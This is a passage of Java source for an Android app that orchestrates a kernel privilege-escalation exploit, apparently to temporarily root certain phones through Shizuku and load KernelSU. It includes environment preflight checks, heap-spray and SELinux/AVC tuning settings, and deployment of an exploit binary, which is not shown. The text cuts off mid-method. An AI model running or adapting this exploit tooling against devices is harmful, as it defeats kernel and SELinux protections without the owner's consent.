package com.hawks.cve99491;

import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.os.Handler;
import android.os.Looper;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

import rikka.shizuku.Shizuku;

/**
 * Non-UI controller for the CVE-2026-99491 diting/garnet temporary-root app.
 *
 * <p>All Shizuku, exploit, asset, manager and preference logic lives here so
 * the Miuix Compose front end can present the same commands and persisted
 * settings without changing the runner contract.
 */
public final class MainController {

    public interface Listener {
        void onLogChanged(String log);
        void onStatusChanged(String status);
        void onBusyChanged(boolean busy);
        void onToast(String message);
        void onManagersChanged(List<ManagerOption> managers, int selectedIndex);
    }

    public static final class ManagerOption {
        public final String name;
        public final String displayName;
        public final String packageName;
        public final String version;
        public final boolean installed;
        public final boolean suitable;
        public final String status;
        public final String reason;
        public final String kmi;
        public final boolean lateLoad;
        public final String label;

        ManagerOption(String name, String displayName, String packageName,
                String version, boolean installed, boolean suitable,
                String status, String reason, String kmi, boolean lateLoad,
                String label) {
            this.name = name;
            this.displayName = displayName;
            this.packageName = packageName;
            this.version = version;
            this.installed = installed;
            this.suitable = suitable;
            this.status = status;
            this.reason = reason;
            this.kmi = kmi;
            this.lateLoad = lateLoad;
            this.label = label;
        }
    }

    public static final class RunParams {
        public String cpu;
        public String spray;
        public String spread;
        public String patchDelay;
        public String avcMode;
        public String avcSched;
        public String avcRounds;
        public String avcTries;
        public String ksudMode;
    }

    private static final String WORK = "/data/local/tmp/cve99491app";
    private static final String LOG_DIR = "/data/local/tmp/cve99491log";
    private static final String PROOF_OUT = "/data/local/tmp/cve99491.out";
    private static final String PROOF_EXEC = "/data/local/tmp/cve99491.exec.out";
    private static final String PROOF_SH = "/data/local/tmp/cve99491.sh.out";
    private static final String PROOF_KSU = "/data/local/tmp/cve99491.ksu.out";
    private static final String RS_CMD = "/data/local/tmp/cve99491.cmd";
    private static final String RS_OUT = "/data/local/tmp/cve99491.cmd.out";
    private static final String RS_STATUS = "/data/local/tmp/cve99491.cmd.status";
    private static final String KO_DEV = "/data/local/tmp/ksu-a12.ko";
    private static final String KO_PATCHED_DEV = "/data/local/tmp/ksu-patched.ko";
    private static final String SYMS_STATIC_DEV = "/data/local/tmp/ko-syms-5.10.246-garnet-diting.txt";
    private static final String SYMS_DYN_DEV = "/data/local/tmp/ko-syms-dynamic.txt";
    private static final String LIBKSUD_DEV = "/data/local/tmp/libksud.so";
    private static final int PERM_REQUEST = 99491;
    // Keep the legacy non-KSU/rootcmd/rootserver code in source, disabled.
    private static final boolean LEGACY_ROOT_TOOLS_ENABLED = false;

    private static final String PREFLIGHT_SCRIPT =
            "echo '###id'; id; "
            + "echo '###idz'; id -Z; "
            + "echo '###enf'; getenforce; "
            + "echo '###dev'; getprop ro.product.device; "
            + "echo '###sdk'; getprop ro.build.version.sdk; "
            + "echo '###boot'; cat /proc/sys/kernel/random/boot_id; "
            + "echo '###uptime'; cut -d. -f1 /proc/uptime; "
            + "echo '###ksu'; grep -i kernelsu /proc/modules 2>/dev/null || true; "
            + "echo '###trace'; "
            + "for p in /sys/kernel/tracing /sys/kernel/debug/tracing; do "
            + "  echo \"path=$p\"; "
            + "  if [ -w \"$p/events/kmem/rss_stat/trigger\" ]; then echo 'trigger=w'; else echo 'trigger=no'; fi; "
            + "  if [ -w \"$p/tracing_on\" ]; then echo 'tracing=w'; else echo 'tracing=no'; fi; "
            + "  if [ -r \"$p/per_cpu/cpu0/trace_pipe_raw\" ]; then echo 'pipe=r'; else echo 'pipe=no'; fi; "
            + "done; "
            + "if [ -e /dev/uhid ]; then echo 'uhid=yes'; else echo 'uhid=no'; fi";

    // User-configurable run params (persisted in SharedPreferences)
    private static final String PREFS = "diting_prefs";
    private static final String K_CPU = "cpu_spec";
    private static final String K_SPRAY = "spray_n";
    private static final String K_SPREAD = "spread_ms";
    private static final String K_PATCH_DELAY = "patch_delay";
    private static final String DEF_PATCH_DELAY = "30";
    private static final String K_AVC_MODE = "avc_mode";
    private static final String DEF_AVC_MODE = "newest";
    private static final String K_AVC_ROUNDS = "avc_rounds";
    private static final String DEF_AVC_ROUNDS = "4";
    private static final String K_ATTEMPTS_LEGACY = "attempts";
    private static final String K_AVC_TRIES = "avc_tries";
    private static final String DEF_AVC_TRIES = "0";
    private static final String K_KSUD_MODE = "ksud_mode";
    private static final String DEF_KSUD_MODE = "finit_module";
    private static final String K_AVC_SCHED = "avc_sched";
    private static final String DEF_AVC_SCHED = "";
    private static final String DEF_CPU = "0-7";
    private static final String DEF_SPRAY = "16384";
    private static final String DEF_SPREAD = "1200";

    private final Context context;
    private final Listener listener;
    private final StringBuilder log = new StringBuilder();
    private final StringBuilder fullLog = new StringBuilder();
    private final Object logSaveLock = new Object();
    private File activeLogFile;
    private FileOutputStream activeLogOut;
    private final Handler main = new Handler(Looper.getMainLooper());
    private final ExecutorService worker = Executors.newSingleThreadExecutor();
    private final ExecutorService managerWorker = Executors.newSingleThreadExecutor();
    private final AtomicBoolean managerScanRunning = new AtomicBoolean(false);
    private final AtomicBoolean managerRescanRequested = new AtomicBoolean(false);
    private final Object managerLock = new Object();
    private volatile boolean busy;
    private boolean permissionRequestedThisSession;
    private String lastProofDump = "";
    private volatile String selectedManager = null;
    private volatile String lastLoggedManager = null;
    private volatile List<ManagerOption> managerOptions = new ArrayList<>();
    private volatile Map<String, ManagerScanner.Candidate> managerCandidates = new HashMap<>();
    private volatile boolean lastScanUsedShell = false;

    public MainController(Context context, Listener listener) {
        this.context = context;
        this.listener = listener;
    }

    // ------------------------------------------------------------------ lifecycle

    private static String appCommitLine() {
        return "[*] App commit: " + BuildInfo.COMMIT;
    }

    public void start() {
        append(appCommitLine());
        refreshManagers();

        Shizuku.addBinderReceivedListenerSticky(new Shizuku.OnBinderReceivedListener() {
            @Override
            public void onBinderReceived() {
                append("[*] Shizuku binder received.");
                refreshStatus();
                schedulePendingLogFlush();
                if (!lastScanUsedShell && shizukuPermissionGranted()) {
                    refreshManagers();
                }
            }
        });
        Shizuku.addBinderDeadListener(new Shizuku.OnBinderDeadListener() {
            @Override
            public void onBinderDead() {
                append("[!] Shizuku binder died (server stopped or device rebooted).");
                refreshStatus();
            }
        });
        Shizuku.addRequestPermissionResultListener(
                new Shizuku.OnRequestPermissionResultListener() {
                    @Override
                    public void onRequestPermissionResult(int requestCode, int grantResult) {
                        append("[*] Shizuku permission result: "
                                + (grantResult == PackageManager.PERMISSION_GRANTED
                                ? "GRANTED" : "DENIED"));
                        refreshStatus();
                        if (grantResult == PackageManager.PERMISSION_GRANTED) {
                            refreshManagers();
                            schedulePendingLogFlush();
                        }
                    }
                });

        checkPreviousRun();
        refreshStatus();
        schedulePendingLogFlush();
    }

    public void destroy() {
        worker.shutdownNow();
        managerWorker.shutdownNow();
    }

    private void runOnMain(Runnable r) {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            r.run();
        } else {
            main.post(r);
        }
    }

    // -------------------------------------------------------------- logging

    private void append(final String line) {
        main.post(new Runnable() {
            @Override
            public void run() {
                if (log.length() > 300_000) {
                    log.delete(0, 100_000);
                }
                log.append(line).append('\n');
                fullLog.append(line).append('\n');
                appendToActiveLog(line);
                if (listener != null) listener.onLogChanged(log.toString());
            }
        });
    }

    private void toast(final String s) {
        main.post(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onToast(s);
            }
        });
    }

    public String getLogText() {
        return log.toString();
    }

    public void clearLog() {
        runOnMain(new Runnable() {
            @Override
            public void run() {
                String initial = appCommitLine();
                log.setLength(0);
                fullLog.setLength(0);
                log.append(initial).append('\n');
                fullLog.append(initial).append('\n');
                if (listener != null) listener.onLogChanged(log.toString());
            }
        });
    }

    public void runInBackground(final String label, final Runnable task) {
        if (busy) {
            toast("A task is already running");
            return;
        }
        busy = true;
        if (listener != null) listener.onBusyChanged(true);
        worker.execute(new Runnable() {
            @Override
            public void run() {
                boolean fullLogStarted = beginRunLog();
                try {
                    task.run();
                } catch (Throwable t) {
                    append("[X] " + label + " crashed: " + t);
                } finally {
                    try {
                        if (fullLogStarted) {
                            finishRunLog();
                        } else {
                            saveCurrentLog();
                        }
                    } catch (Throwable t) {
                        append("[!] could not save full log: " + t);
                    }
                    main.post(new Runnable() {
                        @Override
                        public void run() {
                            busy = false;
                            if (listener != null) listener.onBusyChanged(false);
                            refreshStatus();
                        }
                    });
                }
            }
        });
    }

    public void startCheck() {
        runInBackground("Check", new Runnable() {
            @Override
            public void run() {
                doCheck();
            }
        });
    }

    public void startRoot(final boolean ksu) {
        if (!ksu && !LEGACY_ROOT_TOOLS_ENABLED) {
            toast("Root (non-KSU) is disabled");
            return;
        }
        runInBackground(ksu ? "ksu" : "root", new Runnable() {
            @Override
            public void run() {
                doRoot(ksu);
            }
        });
    }

    public void startQuit() {
        if (!LEGACY_ROOT_TOOLS_ENABLED) return;
        runInBackground("quitroot", new Runnable() {
            @Override
            public void run() {
                sendQuit();
            }
        });
    }

    // ------------------------------------------------------------- status

    private void refreshStatus() {
        StringBuilder sb = new StringBuilder();
        sb.append("package com.hawks.cve99491 | target diting / garnet\n");
        boolean alive = ShizukuShell.binderAlive();
        if (!alive) {
            sb.append("Shizuku: NOT RUNNING\n");
            sb.append("Start it over ADB after every reboot:\n");
            sb.append("  adb shell <manager-apk>/lib/arm64/libshizuku.so\n");
            sb.append("(see README for the exact command)\n");
        } else {
            sb.append("Shizuku: binder OK\n");
            int perm = -1;
            try {
                perm = Shizuku.checkSelfPermission();
            } catch (Throwable t) {
                sb.append("  client not attached: ").append(t).append('\n');
                sb.append("  close and reopen this app after starting Shizuku\n");
            }
            if (perm == PackageManager.PERMISSION_GRANTED) {
                sb.append("  permission: GRANTED\n");
                try {
                    sb.append("  server uid=").append(Shizuku.getUid())
                            .append(" api=").append(Shizuku.getVersion())
                            .append(" selinux=").append(Shizuku.getSELinuxContext()).append('\n');
                } catch (Throwable t) {
                    sb.append("  server query failed: ").append(t).append('\n');
                }
            } else if (perm == PackageManager.PERMISSION_DENIED) {
                sb.append("  permission: NOT GRANTED (tap Grant Shizuku)\n");
            }
        }
        final String status = sb.toString();
        runOnMain(new Runnable() {
            @Override
            public void run() {
                if (listener != null) listener.onStatusChanged(status);
            }
        });
    }

    public void requestShizukuPermission() {
        if (!ShizukuShell.binderAlive()) {
            toast("Start Shizuku over ADB first");
            append("[!] Shizuku is not running. Start it over ADB, then reopen this app.");
            return;
        }
        try {
            permissionRequestedThisSession = true;
            Shizuku.requestPermission(PERM_REQUEST);
            append("[*] Shizuku permission request sent. Tap Allow in the Shizuku dialog.");
        } catch (Throwable t) {
            append("[X] requestPermission failed: " + t);
        }
    }

    // -------------------------------------------------------------- full log files

    private String snapshotFullLog() {
        if (Looper.myLooper() == Looper.getMainLooper()) {
            return fullLog.toString();
        }
        final String[] snapshot = new String[1];
        final CountDownLatch latch = new CountDownLatch(1);
        main.post(new Runnable() {
            @Override
            public void run() {
                snapshot[0] = fullLog.toString();
                latch.countDown();
            }
        });
        try {
            if (!latch.await(2, TimeUnit.SECONDS)) {
                return fullLog.toString();
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            return fullLog.toString();
        }
        return snapshot[0] == null ? "" : snapshot[0];
    }

    private File pendingLogDir() {
        return new File(context.getFilesDir(), "pending_logs");
    }

    private static byte[] readFileBytes(File file) throws Exception {
        FileInputStream in = new FileInputStream(file);
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
            return out.toByteArray();
        } finally {
            in.close();
        }
    }

    private static void writeFileBytes(File file, byte[] data) throws Exception {
        FileOutputStream out = new FileOutputStream(file);
        try {
            out.write(data);
        } finally {
            out.close();
        }
    }

    private static void awaitMain(CountDownLatch latch) {
        try {
            latch.await(2, TimeUnit.SECONDS);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private void appendToActiveLog(String line) {
        synchronized (logSaveLock) {
            if (activeLogOut == null) return;
            try {
                activeLogOut.write((line + "\n").getBytes(StandardCharsets.UTF_8));
                activeLogOut.flush();
            } catch (Throwable ignored) {
            }
        }
    }

    private boolean beginRunLog() {
        final boolean[] ok = new boolean[1];
        final CountDownLatch latch = new CountDownLatch(1);
        main.post(new Runnable() {
            @Override
            public void run() {
                synchronized (logSaveLock) {
                    try {
                        File dir = pendingLogDir();
                        if (!dir.isDirectory() && !dir.mkdirs()) {
                            throw new IOException("cannot create " + dir);
                        }
                        String name = new SimpleDateFormat("yyyy-MM-dd_HH-mm-ss-SSS",
                                Locale.US).format(new Date()) + ".part";
                        File file = new File(dir, name);
                        FileOutputStream out = new FileOutputStream(file);
                        try {
                            out.write(fullLog.toString().getBytes(StandardCharsets.UTF_8));
                            out.flush();
                        } catch (Throwable t) {
                            try { out.close(); } catch (Throwable ignored) {}
                            //noinspection ResultOfMethodCallIgnored
                            file.delete();
                            throw t;
                        }
                        activeLogFile = file;
                        activeLogOut = out;
                        ok[0] = true;
                    } catch (Throwable t) {
                        append("[!] could not start full log file: " + t);
                    }
                }
                latch.countDown();
            }
        });
        awaitMain(latch);
        return ok[0];
    }

    private void finishRunLog() {
        final CountDownLatch latch = new CountDownLatch(1);
        main.post(new Runnable() {
            @Override
            public void run() {
                synchronized (logSaveLock) {
                    if (activeLogOut != null) {
                        try {
                            activeLogOut.flush();
                            activeLogOut.close();
                        } catch (Throwable ignored) {
                        }
                        activeLogOut = null;
                    }
                    if (activeLogFile != null) {
                        String name = activeLogFile.getName();
                        if (name.endsWith(".part")) {
                            File dest = new File(activeLogFile.getParentFile(),
                                    name.substring(0, name.length() - 5) + ".log");
                            //noinspection ResultOfMethodCallIgnored
                            activeLogFile.renameTo(dest);
                        }
                        activeLogFile = null;
                    }
                }
                latch.countDown();
            }
        });
        awaitMain(latch);
        flushPendingLogs();
    }

    private void saveCurrentLog() {
        String content = snapshotFullLog();
        if (content.isEmpty()) return;
        String name = new SimpleDateFormat("yyyy-MM-dd_HH-mm-ss-SSS",
                Locale.US).format(new Date()) + ".log";
        File dir = pendingLogDir();
        if (!dir.isDirectory() && !dir.mkdirs()) {
            append("[!] could not create pending log dir: " + dir);
            return;
        }
        File pending = new File(dir, name);
        try {
            writeFileBytes(pending, content.getBytes(StandardCharsets.UTF_8));
        } catch (Throwable t) {
            append("[!] could not stage full log: " + t);
            return;
        }
        flushPendingLogs();
    }

    private void schedulePendingLogFlush() {
        managerWorker.execute(new Runnable() {
            @Override
            public void run() {
                flushPendingLogs();
            }
        });
    }

    private void flushPendingLogs() {
        synchronized (logSaveLock) {
            File dir = pendingLogDir();
            File[] files = dir.listFiles();
            if (files == null) return;
            // A .part left without a live writer belongs to an interrupted
            // run (panic/reboot/kill). Promote it to a complete pending log.
            for (File file : files) {
                if (!file.isFile() || !file.getName().endsWith(".part")) continue;
                if (activeLogFile != null && file.equals(activeLogFile)) continue;
                File dest = new File(dir, file.getName().substring(0,
                        file.getName().length() - 5) + ".log");
                if (!dest.exists()) {
                    //noinspection ResultOfMethodCallIgnored
                    file.renameTo(dest);
                }
            }
            if (!ShizukuShell.binderAlive()) return;
            files = dir.listFiles();
            if (files == null) return;
            for (File file : files) {
                if (!file.isFile() || !file.getName().endsWith(".log")) continue;
                try {
                    byte[] data = readFileBytes(file);
                    if (data.length == 0) {
                        //noinspection ResultOfMethodCallIgnored
                        file.delete();
                        continue;
                    }
                    ShizukuShell.pushBytes(data, LOG_DIR + "/" + file.getName(),
                            0644, null);
                    if (!file.delete() && file.exists()) {
                        // Leave it for the next flush; push is idempotent.
                    }
                } catch (Throwable ignored) {
                    // Keep the pending file; it will be retried on the next
                    // binder/permission event or run completion.
                }
            }
        }
    }

    // ------------------------------------------------------------ preflight

    private static final class Preflight {
        boolean ok;
        String reason = "";
        String raw = "";
        String bootId = "";
        String id = "";
        String idZ = "";
        String enforce = "";
        String device = "";
        long uptime = -1;
        boolean ksuLoaded;
    }

    private static final class PostState {
        boolean reachable;
        boolean bootSame;
        boolean enforcing;
        boolean ksuLoaded;
        String raw = "";
        String error = "";
    }

    private static String section(String raw, String key) {
        String marker = "###" + key;
        int i = raw.indexOf(marker);
        if (i < 0) return "";
        i = raw.indexOf('\n', i);
        if (i < 0) return "";
        int j = raw.indexOf("\n###", i + 1);
        String s = (j < 0) ? raw.substring(i + 1) : raw.substring(i + 1, j);
        return s.trim();
    }

    private static String firstLine(String s) {
        int i = s.indexOf('\n');
        return (i < 0 ? s : s.substring(0, i)).trim();
    }

    private Preflight preflight(boolean forKsu) {
        Preflight pf = new Preflight();

        if (!ShizukuShell.binderAlive()) {
            pf.reason = "Shizuku server is not running.";
            return pf;
        }

        int perm;
        try {
            perm = Shizuku.checkSelfPermission();
        } catch (Throwable t) {
            pf.reason = "Shizuku client is not attached (" + t
                    + "). Start Shizuku over ADB, then close and reopen this app.";
            return pf;
        }
        if (perm != PackageManager.PERMISSION_GRANTED) {
            pf.reason = "Shizuku permission is not granted.";
            return pf;
        }

        int serverUid;
        try {
            serverUid = Shizuku.getUid();
        } catch (Throwable t) {
            pf.reason = "Cannot query the Shizuku server: " + t;
            return pf;
        }
        if (serverUid != 2000) {
            pf.reason = "Shizuku server runs as uid " + serverUid
                    + ", expected 2000 (ADB shell). Restart Shizuku over ADB,"
                    + " not with root.";
            return pf;
        }

        ShizukuShell.Result r = ShizukuShell.sh(PREFLIGHT_SCRIPT, 25000, null);
        pf.raw = r.stdout;
        if (r.channelDead) {
            pf.reason = "Shell channel died during preflight: " + r.error;
            return pf;
        }
        if (r.timedOut) {
            pf.reason = "Preflight command timed out.";
            return pf;
        }

        pf.id = firstLine(section(pf.raw, "id"));
        pf.idZ = firstLine(section(pf.raw, "idz"));
        pf.enforce = firstLine(section(pf.raw, "enf"));
        pf.device = firstLine(section(pf.raw, "dev"));
        pf.bootId = firstLine(section(pf.raw, "boot"));
        String up = firstLine(section(pf.raw, "uptime"));
        try {
            pf.uptime = Long.parseLong(up.trim());
        } catch (NumberFormatException ignored) {
        }
        String ksu = section(pf.raw, "ksu").toLowerCase(Locale.US);
        pf.ksuLoaded = ksu.contains("kernelsu");

        boolean triggerW = false, tracingW = false, pipeR = false, uhid = false;
        String trace = section(pf.raw, "trace").toLowerCase(Locale.US);
        String[] traceLines = trace.split("\n");
        boolean pathTrigger = false, pathTracing = false, pathPipe = false;
        for (String rawLine : traceLines) {
            String line = rawLine.trim();
            if (line.startsWith("path=")) {
                if (pathTrigger && pathTracing && pathPipe) {
                    triggerW = true;
                    tracingW = true;
                    pipeR = true;
                }
                pathTrigger = pathTracing = pathPipe = false;
            } else if (line.equals("trigger=w")) {
                pathTrigger = true;
            } else if (line.equals("tracing=w")) {
                pathTracing = true;
            } else if (line.equals("pipe=r")) {
                pathPipe = true;
            } else if (line.equals("uhid=yes")) {
                uhid = true;
            }
        }
        if (pathTrigger && pathTracing && pathPipe) {
            triggerW = tracingW = pipeR = true;
        }

        List<String> problems = new ArrayList<>();
        if (!pf.id.contains("uid=2000(shell)")) {
            problems.add("shell is not uid 2000 (" + pf.id + ")");
        }
        if (!pf.idZ.contains("u:r:shell:s0")) {
            problems.add("SELinux domain is not u:r:shell:s0 (" + pf.idZ + ")");
        }
        if (!"Enforcing".equals(pf.enforce)) {
            problems.add("SELinux is '" + pf.enforce + "', not Enforcing");
        }
        if (!"diting".equals(pf.device) && !"garnet".equals(pf.device)) {
            problems.add("ro.product.device='" + pf.device + "', not diting or garnet");
        }
        if (pf.uptime < 60) {
            problems.add("uptime is " + pf.uptime + "s, need >= 60s after boot");
        }
        if (pf.bootId.isEmpty()) {
            problems.add("cannot read boot_id");
        }
        if (!(triggerW && tracingW && pipeR)) {
            problems.add("tracefs rss_stat trigger / tracing_on / trace_pipe_raw not usable");
        }
        if (!uhid) {
            problems.add("/dev/uhid missing");
        }
        if (forKsu && pf.ksuLoaded) {
            problems.add("KernelSU is already loaded (/proc/modules); reboot first");
        }

        pf.ok = problems.isEmpty();
        pf.reason = pf.ok ? "" : join(problems, "; ");
        return pf;
    }

    private static String join(List<String> items, String sep) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < items.size(); i++) {
            if (i > 0) sb.append(sep);
            sb.append(items.get(i));
        }
        return sb.toString();
    }

    private void doCheck() {
        append("========== Check ==========");
        if (!ShizukuShell.binderAlive()) {
            append("[X] Shizuku is not running. Start it over ADB, then reopen the app.");
            return;
        }
        int perm;
        try {
            perm = Shizuku.checkSelfPermission();
        } catch (Throwable t) {
            append("[X] Shizuku client not attached: " + t);
            append("    Start Shizuku over ADB, then close and reopen this app.");
            return;
        }
        if (perm != PackageManager.PERMISSION_GRANTED) {
            append("[!] Shizuku permission not granted.");
            if (!permissionRequestedThisSession) {
                main.post(new Runnable() {
                    @Override
                    public void run() {
                        requestShizukuPermission();
                    }
                });
            } else {
                append("    Tap 'Grant Shizuku' and Allow the request.");
            }
            return;
        }

        try {
            append("Shizuku uid=" + Shizuku.getUid()
                    + " api=" + Shizuku.getVersion()
                    + " selinux=" + Shizuku.getSELinuxContext());
        } catch (Throwable t) {
            append("[X] Shizuku query failed: " + t);
            return;
        }

        Preflight pf = preflight(false);
        append("raw device report:");
        for (String line : pf.raw.split("\n")) {
            if (!line.trim().isEmpty()) append("  " + line);
        }
        if (pf.ok) {
            append("[+] Preflight PASS: diting or garnet, Enforcing, shell domain, uid 2000,"
                    + " uptime " + pf.uptime + "s, tracefs/uhid usable.");
        } else {
            append("[-] Preflight FAIL: " + pf.reason);
            append("[!] Fix the preflight issue before attempting the exploit;"
                    + " if SELinux is not Enforcing or the device rebooted/panicked,"
                    + " reboot to a clean, settled boot first.");
        }
    }

    // --------------------------------------------------------------- root flows

    private String getPref(String k, String def) {
        return context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(k, def);
    }

    private void setPref(String k, String v) {
        context.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putString(k, v).apply();
    }

    public RunParams loadRunParams() {
        RunParams p = new RunParams();
        p.cpu = getPref(K_CPU, DEF_CPU);
        p.spray = getPref(K_SPRAY, DEF_SPRAY);
        p.spread = getPref(K_SPREAD, DEF_SPREAD);
        p.patchDelay = getPref(K_PATCH_DELAY, DEF_PATCH_DELAY);
        p.avcMode = getPref(K_AVC_MODE, DEF_AVC_MODE);
        p.avcSched = getPref(K_AVC_SCHED, DEF_AVC_SCHED);
        p.avcRounds = getPref(K_AVC_ROUNDS,
                getPref(K_ATTEMPTS_LEGACY, DEF_AVC_ROUNDS));
        p.avcTries = getPref(K_AVC_TRIES, DEF_AVC_TRIES);
        p.ksudMode = getPref(K_KSUD_MODE, DEF_KSUD_MODE);
        return p;
    }

    /** Validate and persist the same keys the old Run params dialog saved. */
    public String saveRunParams(RunParams p) {
        if (p == null) return "Invalid run params.";
        String err = validateRunParams(p.cpu, p.spray, p.spread, p.patchDelay,
                p.avcMode, p.avcSched, p.avcRounds, p.avcTries, p.ksudMode);
        if (err != null) return err;
        setPref(K_CPU, p.cpu);
        setPref(K_SPRAY, p.spray);
        setPref(K_SPREAD, p.spread);
        setPref(K_PATCH_DELAY, p.patchDelay);
        setPref(K_AVC_MODE, p.avcMode);
        setPref(K_AVC_SCHED, p.avcSched);
        setPref(K_ATTEMPTS_LEGACY, p.avcRounds);
        setPref(K_AVC_ROUNDS, p.avcRounds);
        setPref(K_AVC_TRIES, p.avcTries);
        setPref(K_KSUD_MODE, p.ksudMode);
        return null;
    }

    private static boolean isNumericInRange(String s, long min, long max) {
        if (s == null) return false;
        String t = s.trim();
        if (t.isEmpty() || !t.matches("[0-9]+")) return false;
        try {
            long v = Long.parseLong(t);
            return v >= min && v <= max;
        } catch (NumberFormatException e) {
            return false;
        }
    }

    private static boolean validCpuSpec(String s) {
        if (s == null) return false;
        String t = s.trim();
        if (t.isEmpty() || t.length() > 64) return false;
        String[] parts = t.split(",", -1);
        int mask = 0;
        for (String p : parts) {
            if (p.isEmpty()) return false;
            int dash = p.indexOf('-');
            try {
                if (dash >= 0) {
                    if (p.indexOf('-', dash + 1) >= 0) return false;
                    String sa = p.substring(0, dash);
                    String sb = p.substring(dash + 1);
                    if (!sa.matches("[0-9]+") || !sb.matches("[0-9]+")) return false;
                    int a = Integer.parseInt(sa);
                    int b = Integer.parseInt(sb);
                    if (a < 0 || b > 7 || a > b) return false;
                    for (int c = a; c <= b; c++) mask |= 1 << c;
                } else {
                    if (!p.matches("[0-9]+")) return false;
                    int a = Integer.parseInt(p);
                    if (a < 0 || a > 7) return false;
                    mask |= 1 << a;
                }
            } catch (NumberFormatException e) {
                return false;
            }
        }
        return mask != 0;
    }

    private static boolean validAvcMode(String s) {
        return "newest".equals(s) || "allcand".equals(s)
                || "percan".equals(s) || "classic".equals(s);
    }

    private static boolean validKsudMode(String s) {
        return "finit_module".equals(s) || "late-load".equals(s);
    }

    private static boolean validAvcSchedule(String s) {
        if (s == null) return false;
        if (s.isEmpty()) return true;
        int total = 0;
        String[] parts = s.split(",", -1);
        for (String p : parts) {
            String[] toks = p.split(":", -1);
            if (toks.length < 2 || toks.length > 3) return false;
            if (!validAvcMode(toks[0])) return false;
            if (!isNumericInRange(toks[1], 1, 16)) return false;
            if (toks.length == 3 && !isNumericInRange(toks[2], 0, 500)) return false;
            total += Integer.parseInt(toks[1].trim());
            if (total > 16) return false;
        }
        return total > 0;
    }

    private static boolean validPkgName(String s) {
        return s != null && s.matches("[A-Za-z][A-Za-z0-9_]*(\\.[A-Za-z][A-Za-z0-9_]*)+");
    }

    private static String validateRunParams(String cpu, String spray, String spread,
            String delay, String avcMode, String sched, String avcRounds,
            String avcTries, String ksudMode) {
        if (!validCpuSpec(cpu)) return "CPU spec must look like 0, 0-7, 4-7 or 0,2 (CPUs 0-7).";
        if (!isNumericInRange(spray, 1, 65536)) return "Spray count must be 1..65536.";
        if (!isNumericInRange(spread, 1, 60000)) return "Spread ms must be 1..60000.";
        if (!isNumericInRange(delay, 0, 500)) return "Patch delay must be 0..500 ms.";
        if (!validAvcMode(avcMode)) return "Invalid AVC mode.";
        if (!validAvcSchedule(sched)) {
            return "Invalid AVC hybrid schedule (rounds 1..16, delay 0..500, max 16 total rounds).";
        }
        if (!isNumericInRange(avcRounds, 1, 16)) return "AVC rounds must be 1..16.";
        if (!isNumericInRange(avcTries, 0, 16))
            return "AVC tries must be 0 (auto) or 1..16.";
        if (!validKsudMode(ksudMode)) return "Invalid ksud mode.";
        return null;
    }

    private void doRoot(boolean ksu) {
        if (!ksu && !LEGACY_ROOT_TOOLS_ENABLED) {
            append("[*] Root (non-KSU) is disabled in this build.");
            return;
        }
        append("========== " + (ksu ? "Root + KernelSU" : "Root (non-KSU)") + " ==========");
        lastProofDump = "";
        writeMarker("STARTED " + now() + " mode=" + (ksu ? "ksu" : "exp"));

        String spray = getPref(K_SPRAY, DEF_SPRAY).trim();
        String spread = getPref(K_SPREAD, DEF_SPREAD).trim();
        String cpu = getPref(K_CPU, DEF_CPU).trim();
        String delay = getPref(K_PATCH_DELAY, DEF_PATCH_DELAY).trim();
        String avcMode = getPref(K_AVC_MODE, DEF_AVC_MODE).trim();
        String sched = getPref(K_AVC_SCHED, DEF_AVC_SCHED).trim();
        String avcRounds = getPref(K_AVC_ROUNDS,
                getPref(K_ATTEMPTS_LEGACY, DEF_AVC_ROUNDS)).trim();
        String avcTries = getPref(K_AVC_TRIES, DEF_AVC_TRIES).trim();
        String ksudMode = getPref(K_KSUD_MODE, DEF_KSUD_MODE).trim();
        String paramErr = validateRunParams(cpu, spray, spread, delay,
                avcMode, sched, avcRounds, avcTries, ksudMode);
        if (paramErr != null) {
            append("[-] Invalid stored run params: " + paramErr);
            append("[!] Open a root button and re-enter valid Run params.");
            writeMarker("DONE invalid-params " + now());
            return;
        }

        Preflight pf = preflight(ksu);
        if (!pf.ok) {
            append("[-] Preflight FAIL: " + pf.reason);
            append("[!] Aborting without touching the kernel. Fix the preflight"
                    + " issue before retrying; if SELinux is not Enforcing or the"
                    + " device rebooted/panicked, reboot to a clean, settled boot"
                    + " first.");
            writeMarker("DONE aborted-preflight " + now());
            return;
        }
        append("[+] Preflight PASS: boot=" + pf.bootId + " uptime=" + pf.uptime
                + "s selinux=" + pf.enforce);
        append("[*] shell: " + pf.id);
        append("[*] domain: " + pf.idZ);

        try {
            // Legacy rootserver channel files are only needed when the
            // legacy tools are enabled; skip the world-writable pre-create.
            if (LEGACY_ROOT_TOOLS_ENABLED) ensureChannelFiles();
            String symsPath = SYMS_STATIC_DEV;

            if (ksu) {
                ShizukuShell.pushAsset(context.getAssets(), "exp-ksu", WORK + "/exp-ksu", 0755,
                        this::append);
                ManagerOption mgr = selectedManagerOptionSnapshot();
                if (mgr == null) {
                    throw new java.io.IOException("no root manager selected; install a "
                            + "KernelSU-compatible manager and reopen the app");
                }
                if (!mgr.suitable) {
                    throw new java.io.IOException("manager " + mgr.packageName
                            + " is not usable: " + mgr.reason);
                }
                if (!validPkgName(mgr.packageName)) {
                    throw new java.io.IOException("invalid manager package name: "
                            + mgr.packageName);
                }
                ManagerScanner.Candidate cand = managerCandidates.get(mgr.packageName);
                if (cand == null) {
                    throw new java.io.IOException("manager payload for " + mgr.packageName
                            + " is missing from the last scan; reopen the app to rescan");
                }

